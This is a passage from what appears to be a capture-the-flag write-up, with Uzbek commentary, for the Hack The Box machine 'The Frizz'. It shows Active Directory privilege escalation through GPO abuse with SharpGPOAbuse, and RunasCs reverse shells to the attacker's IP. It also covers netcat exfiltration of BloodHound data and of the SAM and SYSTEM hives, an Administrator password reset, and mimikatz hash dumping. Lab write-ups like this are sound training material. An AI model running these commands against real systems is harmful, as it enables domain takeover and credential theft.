            2025-03-19T16:21:51.9451868-07:00|INFORMATION|LDAP channel closed, w
            aiting for consumers



The Frizz                                                                              25

## Page 26

2025-03-19T16:22:22.3514306-07:00|INFORMATION|Status: 0 objects finish
             ed (+0 0)/s -- Using 36 MB RAM
             2025-03-19T16:22:35.9139333-07:00|INFORMATION|Consumers finished, cl
             osing output channel
             2025-03-19T16:22:35.9608117-07:00|INFORMATION|Output channel closed,
             waiting for output task to complete
             Closing writers
             2025-03-19T16:22:36.4920566-07:00|INFORMATION|Status: 112 objects fini
             shed (+112 2.545455)/s -- Using 43 MB RAM
             2025-03-19T16:22:36.4920566-07:00|INFORMATION|Enumeration finished i
             n 00:00:44.7062401
             2025-03-19T16:22:36.8514312-07:00|INFORMATION|SharpHound Enumerati
             on Completed at 4:22 PM on 3/19/2025! Happy Graphing!


             frizz\f.frizzle@FRIZZDC C:\Temp>nc -w 3 10.10.14.109 4444 < "C:\Temp\2025
             0319162234_frizzle.zip"

             ============================================


             ┌──(kali ㉿kali)-[~]
             └─$ nc -lvnp 4444 > frizzle.zip
             listening on [any] 4444 ...
             connect to [10.10.14.109] from (UNKNOWN) [10.10.11.60] 56004

            Privilage Escalation (Huquqlarni oshirish)
            Endi TGT olamiz M.schoolbus useri uchun. Agar ssh ishlamasa machine reset
            qilish kerak. Qo’li qichiganla topiladi


             ┌──(kali ㉿kali)-[~/Downloads]
             └─$ klist
             klist: No credentials cache found (filename: M.schoolbus.ccache)


                      ㉿
             ┌──(kali kali)-[~/Downloads]
             └─$ kinit M.schoolbus@FRIZZ.HTB
             Password for M.schoolbus@FRIZZ.HTB:




The Frizz                                                                                26

## Page 27

㉿
            ┌──(kali kali)-[~/Downloads]
            └─$ klist
            Ticket cache: FILE:M.schoolbus.ccache
            Default principal: M.schoolbus@FRIZZ.HTB


            Valid starting Expires       Service principal
            03/19/2025 20:35:04 03/20/2025 06:35:04 krbtgt/FRIZZ.HTB@FRIZZ.HTB
                renew until 03/20/2025 20:34:42



                   ㉿
            ┌──(kali kali)-[~/Downloads]
            └─$ ssh M.schoolbus@FRIZZ.HTB -K


            PowerShell 7.4.5
            PS C:\Users\M.SchoolBus>




The Frizz                                                                        27

## Page 28

Bizda GPO yozish huquqi bor



               https://github.com/antonioCoco/RunasCs/releases/tag/v1.5



            Runas.exe



               https://github.com/byronkg/SharpGPOAbuse/releases




The Frizz                                                                 28

## Page 29

SharpGPOAbuse.exe

            Ko’chirib Temphga yuklimiz


              PS C:\> cd Temp
              PS C:\Temp> Invoke-WebRequest -Uri "http://10.10.14.109:8000/SharpGPOAb
              use.exe" -OutFile "C:\Temp\SharpGPOAbuse.exe"
              PS C:\Temp> Invoke-WebRequest -Uri "http://10.10.14.109:8000/RunasCs.ex
              e" -OutFile "C:\Temp\RunasCs.exe"
              PS C:\Temp> dir

                Directory: C:\Temp


              Mode           LastWriteTime       Length Name
              ----         -------------   ------ ----
              -a---      3/19/2025 5:39 PM      51712 RunasCs.exe
              -a---      3/19/2025 5:39 PM         80896 SharpGPOAbuse.exe

              PS C:\Temp> New-GPO -Name evils | New-GPLink -Target "OU=DOMAIN C
              ONTROLLERS,DC=FRIZZ,DC=HTB" -LinkEnabled Yes


              GpoId    : 6895da69-7b67-44a5-8150-f1219952e58a
              DisplayName : evils
              Enabled : True
              Enforced : False
              Target  : OU=Domain Controllers,DC=frizz,DC=htb
              Order    :2

              PS C:\Temp> .\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount M.Sch
              oolBus --GPOName evils
              [+] Domain = frizz.htb
              [+] Domain Controller = frizzdc.frizz.htb
              [+] Distinguished Name = CN=Policies,CN=System,DC=frizz,DC=htb
              [+] SID Value of M.SchoolBus = S-1-5-21-2386970044-1145388522-2932701
              813-1106
              [+] GUID of "evils" is: {6895DA69-7B67-44A5-8150-F1219952E58A}
              [+] Creating file \\frizz.htb\SysVol\frizz.htb\Policies\{6895DA69-7B67-44A5-




The Frizz                                                                                    29

## Page 30

8150-F1219952E58A}\Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf
              [+] versionNumber attribute changed successfully
              [+] The version number in GPT.ini was increased successfully.
              [+] The GPO was modified to include a new local admin. Wait for the GPO ref
              resh cycle.
              [+] Done!
              PS C:\Temp> gpupdate /force
              Updating policy...


              Computer Policy update has completed successfully.
              User Policy update has completed successfully.

            Endi netcat bilan tinglimiz va RunasCs.exe ishlatamiz


              PS C:\Temp> .\RunasCs.exe M.SchoolBus !suBcig@MehTed!R cmd.exe -r 10.1
              0.14.109:4444
              [+] Running in session 0 with process function CreateProcessWithLogonW()
              [+] Using Station\Desktop: Service-0x0-70b5c$\Default
              [+] Async process 'C:\Windows\system32\cmd.exe' with pid 2396 created in
              background.
              PS C:\Temp>
              =======================================================
                      ㉿
              ┌──(kali kali)-[~/Downloads]
              └─$ nc -lvnp 4444
              listening on [any] 4444 ...
              connect to [10.10.14.109] from (UNKNOWN) [10.10.11.60] 56023
              Microsoft Windows [Version 10.0.20348.3207]
              (c) Microsoft Corporation. All rights reserved.

              C:\Windows\system32>
              C:\Windows\system32>type c:\users\administrator\Desktop\root.txt
              type c:\users\administrator\Desktop\root.txt
              a1d4a462107bc2267d2af068b019e369694

              C:\Users>type f.frizzle\Desktop\user.txt




The Frizz                                                                                   30

## Page 31

type f.frizzle\Desktop\user.txt
              4a279e844a63ab3a5f375ba3438da57969e


            Administratorga kirib boshqa userlarni hashini olish


              C:\Windows\system32>net user Administrator P@ssw0rd123
              net user Administrator P@ssw0rd123
              The command completed successfully.

              PS C:\Temp> .\RunasCs.exe administrator P@ssw0rd123 cmd.exe -r 10.10.14.1
              09:5555
              ======================================
                       ㉿
              ┌──(kali kali)-[~]
              └─$ nc -lvnp 5555
              listening on [any] 5555 ...
              connect to [10.10.14.109] from (UNKNOWN) [10.10.11.60] 50427
              Microsoft Windows [Version 10.0.20348.3207]
              (c) Microsoft Corporation. All rights reserved.


              C:\Windows\system32>whoami
              whoami
              frizz\administrator


              C:\Windows\system32>


              C:\Temp>reg save HKLM\SAM C:\Temp\SAM
              reg save HKLM\SAM C:\Temp\SAM
              The operation completed successfully.


              C:\Temp>reg save HKLM\SYSTEM C:\Temp\SYSTEM
              reg save HKLM\SYSTEM C:\Temp\SYSTEM
              The operation completed successfully.


              C:\Temp>dir
              dir
              Volume in drive C has no label.
              Volume Serial Number is D129-C3DA



The Frizz                                                                                 31

## Page 32

Directory of C:\Temp


            03/19/2025 06:38 PM     <DIR>          .
            03/19/2025 06:30 PM        1,355,680 mimikatz.exe
            03/19/2025 06:24 PM          51,712 RunasCs.exe
            03/19/2025 06:37 PM          40,960 SAM
            03/19/2025 06:24 PM         80,896 SharpGPOAbuse.exe
            03/19/2025 06:38 PM       14,000,128 SYSTEM
                    5 File(s)   15,529,376 bytes

            C:\Temp>nc -w 3 10.10.14.109 4444 < SAM
            nc -w 3 10.10.14.109 4444 < SAM


            C:\Temp>nc -w 3 10.10.14.109 4444 < SYSTEM
            nc -w 3 10.10.14.109 4444 < SYSTEM


                    ㉿
            ┌──(kali kali)-[~]
            └─$ nc -lvnp 4444 > SAM
            listening on [any] 4444 ...
            connect to [10.10.14.109] from (UNKNOWN) [10.10.11.60] 49580


                    ㉿
            ┌──(kali kali)-[~]
            └─$ nc -lvnp 4444 > SYSTEM
            listening on [any] 4444 ...
            connect to [10.10.14.109] from (UNKNOWN) [10.10.11.60] 49582


            C:\Temp>mimikatz.exe
            mimikatz.exe


             .#####. mimikatz 2.2.0 (x64) #19041 Aug 10 2021 17:19:53
            .## ^ ##. "A La Vie, A L'Amour" - (oe.eo)
            ## / \ ## /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
            ## \ / ##    > https://blog.gentilkiwi.com/mimikatz
            '## v ##'    Vincent LE TOUX            ( vincent.letoux@gmail.com )
             '#####'     > https://pingcastle.com / https://mysmartlogon.com ***/




The Frizz                                                                            32

## Page 33

mimikatz # lsadump::sam /system:C:\Temp\SYSTEM /sam:C:\Temp\SAM
            Domain : FRIZZDC
            SysKey : 02a7ae01010ecbfb70406e489a435ec7
            Local SID : S-1-5-21-3873670720-2504411258-3912888090


            SAMKey : 955b8e610ae76fc77ed8f9dc041048be


            RID : 000001f4 (500)
            User : Administrator
             Hash NTLM: c299f8b2acc2da429d3a35953b3854d7


            RID : 000001f5 (501)
            User : Guest


            RID : 000001f7 (503)
            User : DefaultAccount


            RID : 000001f8 (504)
            User : WDAGUtilityAccount




The Frizz                                                                     33
